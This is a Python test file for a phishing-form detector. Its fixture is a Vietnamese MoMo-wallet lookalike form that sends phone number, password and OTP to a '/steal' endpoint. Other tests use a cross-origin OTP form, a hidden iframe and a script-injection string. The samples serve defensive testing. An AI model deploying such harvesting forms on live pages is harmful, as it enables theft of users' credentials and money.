from app.services.security.form_rules import analyze_forms, classify_input

PHISH = ("<form action='https://collect-otp.momo-khuyenmai-tet.xyz/steal' method='POST'>"
         "<input type='tel' name='phone' placeholder='Số điện thoại ví MoMo'/>"
         "<input type='password' name='password' placeholder='Mật khẩu ví'/>"
         "<input type='text' name='otp' placeholder='Nhập mã OTP 6 số'/>"
         "<button type='submit'>Xác nhận nhận 500.000đ</button></form>")


def test_classify_inputs():
    assert classify_input({"type": "text", "name": "otp_code"}) == {"otp"}
    assert classify_input({"type": "text", "placeholder": "Nhập mã xác thực"}) == {"otp"}
    assert classify_input({"type": "password", "name": "pwd"}) == {"password"}
    assert classify_input({"type": "text", "autocomplete": "cc-number"}) == {"card_number"}
    assert classify_input({"type": "text", "name": "cvv"}) == {"cvv"}
    assert classify_input({"type": "text", "placeholder": "Số CCCD"}) == {"cccd"}
    assert classify_input({"type": "tel", "name": "phone"}) == set()
    assert classify_input({"type": "hidden", "name": "otp"}) == set()


def test_phishing_form_on_brand_lookalike():
    r = analyze_forms(PHISH, "momo-khuyenmai-tet.xyz", official=False, brand_context=True)
    assert r.suspicious_fields == ["otp", "password"] or r.suspicious_fields == ["password", "otp"]
    assert set(r.suspicious_fields) == {"password", "otp"} and r.sensitive
    assert any(s.public_code == "SENSITIVE_OTP_PIN_FORM" for s in r.signals)
    # form posts to a subdomain of the same registrable domain: not cross-origin
    assert not any(s.code == "CROSS_ORIGIN_FORM_ACTION" for s in r.signals)


def test_official_domain_has_no_form_findings_but_text_is_returned():
    r = analyze_forms(PHISH, "momo.vn", official=True, brand_context=False)
    assert r.signals == [] and r.suspicious_fields == [] and "Xác nhận" in r.visible_text


def test_plain_login_form_is_not_suspicious():
    html = "<form action='/login'><input type='text' name='email'/><input type='password' name='password'/></form>"
    r = analyze_forms(html, "myshop.vn", official=False, brand_context=False)
    assert r.signals == [] and r.suspicious_fields == [] and not r.sensitive


def test_password_counts_when_brand_is_imitated():
    html = "<form><input type='password' name='password'/></form>"
    r = analyze_forms(html, "x.xyz", official=False, brand_context=True)
    assert r.suspicious_fields == ["password"] and r.sensitive


def test_cross_origin_action_and_hidden_iframe():
    html = ("<form action='https://other-site.com/collect'><input name='otp'/></form>"
            "<iframe src='https://x.com' style='display: none'></iframe>")
    r = analyze_forms(html, "shop.com", official=False, brand_context=False)
    codes = {s.code for s in r.signals}
    assert {"SENSITIVE_FORM_FIELDS", "CROSS_ORIGIN_FORM_ACTION", "HIDDEN_IFRAME"} <= codes


def test_label_association_and_garbage_html():
    html = "<label for='c'>Mã OTP</label><input id='c' name='x'/><label>Số thẻ <input name='y'/></label>"
    r = analyze_forms(html, "a.xyz", official=False, brand_context=False)
    assert set(r.suspicious_fields) == {"otp", "card_number"}
    assert analyze_forms("<<<>>> <form <input", "a.xyz", False, False) is not None
    assert analyze_forms("", "a.xyz", False, False).signals == []
    assert "alert" not in analyze_forms("<script>alert(1)</script><p>hello</p>", "a.xyz", False, False).visible_text
